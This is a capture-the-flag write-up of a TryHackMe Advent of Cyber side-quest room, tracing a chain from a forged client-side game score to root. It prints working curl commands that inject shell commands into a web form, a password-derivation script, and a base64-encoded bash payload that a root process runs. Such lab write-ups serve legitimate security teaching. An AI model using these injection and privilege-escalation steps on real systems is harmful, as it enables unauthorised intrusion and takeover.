# THM AoC SQ — SQ1: The Unwinnable Game — TryHackMe

**Platform:** TryHackMe (Advent of Cyber — Side Quest) · **Difficulty:** easy · **Date:** 2026-12-03

## Summary
A Flask web app ("Cypher Creek Ransom Portal") serves a whack-a-mole game whose score is validated **client-side** — the HMAC signing secret sits in the game's JavaScript. Forging a winning score opens a "prize vault" that exposes a household file-recovery form. That form passes its input **straight into a shell**, giving command injection and RCE as the `relay` user. A deterministic "key rotation" script then hands you the `operator` password, and a **root-run** maintenance runner that executes any operator-owned script dropped in `~/maintenance` takes you to root. Five flags, one short chain, no brute force.

## Enumeration
Full port scan — SSH plus a Flask/Werkzeug app on 31337.
```
nmap -sC -sV -p- -oN nmap.txt TARGET
```
The game posts a score to `/api/score` with an HMAC-SHA256 signature. The secret is in the client JS:
```
curl -s http://TARGET:31337/static/game.js
```
```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  // data.won === true -> redirect to /vault
}
```
Any score >= 100 wins. The game speeds up geometrically so it's unwinnable by hand — the point is you don't play, you forge.

## Foothold
### Task 1 — forge the score, open the vault
Compute the HMAC for an arbitrary high score and POST it; the win sets a Flask `session` cookie, which unlocks `/vault`.
```
SECRET="yeti-loves-round-numbers"; s=1000
sig=$(printf '%s' "$s" | openssl dgst -sha256 -hmac "$SECRET" | awk '{print $2}')
curl -s -i -c vault.jar -X POST http://TARGET:31337/api/score \
     -H 'Content-Type: application/json' -d "{\"score\": $s, \"sig\": \"$sig\"}"
```
Response: `{"message":"That's... not supposed to happen.","ok":true,"won":true}` plus `Set-Cookie: session=...`. Read the vault:
```
curl -s -b vault.jar http://TARGET:31337/vault
```
Flag 1 is printed on the page. The vault also exposes a "recover a household" form posting `household=` to `/api/recover`.

### Task 2 — command injection -> RCE as relay
The backend helper (`recover.sh`) drops the household name straight into a shell. Confirm with `; id`:
```
curl -s -b vault.jar -X POST http://TARGET:31337/api/recover \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'household=creekside_inn; id'
```
Output contains `uid=1001(relay) gid=1001(relay)`. Read the foothold flag straight away:
```
curl -s -b vault.jar -X POST http://TARGET:31337/api/recover \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'household=x; cat /home/relay/user.txt'
```

## Privilege escalation
### Task 3 — the relay's notes to itself
```
curl -s -b vault.jar -X POST http://TARGET:31337/api/recover \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'household=x; cat /opt/cypher-stream/flag_enum.txt'
```
The "notes" are the comments in `/opt/cypher-stream/keygen.py`:
```python
#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.
Derives from the box's own hostname plus our fixed rotation salt.
Deterministic, no state to lose, no secret to leak in a config file.
Do not commit the salt anywhere public. (B.)
"""
import hashlib, socket
ROTATION_SALT = "ransommit-cypher-2026"
def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
if __name__ == "__main__":
    print(operator_password())
```

### Task 4 — same recipe, every time -> operator
The password is deterministic, so run keygen on the box, pipe it into `su operator`, and read the flag:
```
curl -s -b vault.jar -X POST http://TARGET:31337/api/recover \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'household=x; PW=$(python3 /opt/cypher-stream/keygen.py); echo "$PW" | su operator -c "cat /home/operator/operator.txt"'
```

### Task 5 — the root maintenance runner
A **root** process (`relay-maintenance-runner.py`, confirmed with `ps`) watches `/home/operator/maintenance/` and `/bin/bash`-executes any operator-owned file dropped there, then deletes it, within a few seconds. No sudo needed — operator just drops a script.

Payload (what root runs):
```bash
#!/bin/bash
cat /root/root.txt > /tmp/rootflag 2>&1
id >> /tmp/rootflag
chmod 644 /tmp/rootflag
```
Base64-encode the payload to survive the nested-quote layers through the injection, drop it as operator:
```
curl -s -b vault.jar -X POST http://TARGET:31337/api/recover \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'household=x; PW=$(python3 /opt/cypher-stream/keygen.py); echo "$PW" | su operator -c "echo IyEvYmluL2Jhc2gKY2F0IC9yb290L3Jvb3QudHh0ID4gL3RtcC9yb290ZmxhZyAyPiYxCmlkID4+IC90bXAvcm9vdGZsYWcKY2htb2QgNjQ0IC90bXAvcm9vdGZsYWcK | base64 -d > /home/operator/maintenance/pwn.sh"'
```
Wait a few seconds for the root runner, then read the result:
```
curl -s -b vault.jar -X POST http://TARGET:31337/api/recover \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'household=x; cat /tmp/rootflag'
```
Output ends with `uid=0(root) gid=0(root) groups=0(root)` — root.

## Payloads & code
- HMAC score forge: `sig = openssl dgst -sha256 -hmac "yeti-loves-round-numbers" <score>`, POST `{score, sig}` to `/api/score`.
- Command-injection probe: `household=creekside_inn; id`
- File read via injection: `household=x; cat /home/relay/user.txt`
- Root payload base64 (`IyEvYmluL2Jhc2gK...`) decodes to the bash script in Task 5.

## Flags / Answers
- Task 1 (vault): `THM{REDACTED}`
- Task 2 (relay / user.txt): `THM{REDACTED}`
- Task 3 (keygen comments): `THM{REDACTED}`
- Task 4 (operator): `THM{REDACTED}`
- Task 5 (root): `THM{REDACTED}`

## Lessons
- Never trust a client-side scoreboard — if the browser signs the score, the secret is in the browser. Forge it.
- The instant you have RCE, read the flag before anything else; the household name went straight into a shell.
- Deterministic "key rotation" (hash of hostname + fixed salt) isn't a secret — run it on the box and it hands you the next user's password.
- A root runner that executes user-owned scripts from a writable dir is a free root; drop the payload, wait, read the flag.

## Red herrings
- SSH on 22 — no brute force needed; the room even nudges you away from spraying passwords.
- Trying to actually win the game or chase "round numbers" — the secret name is just the HMAC key.
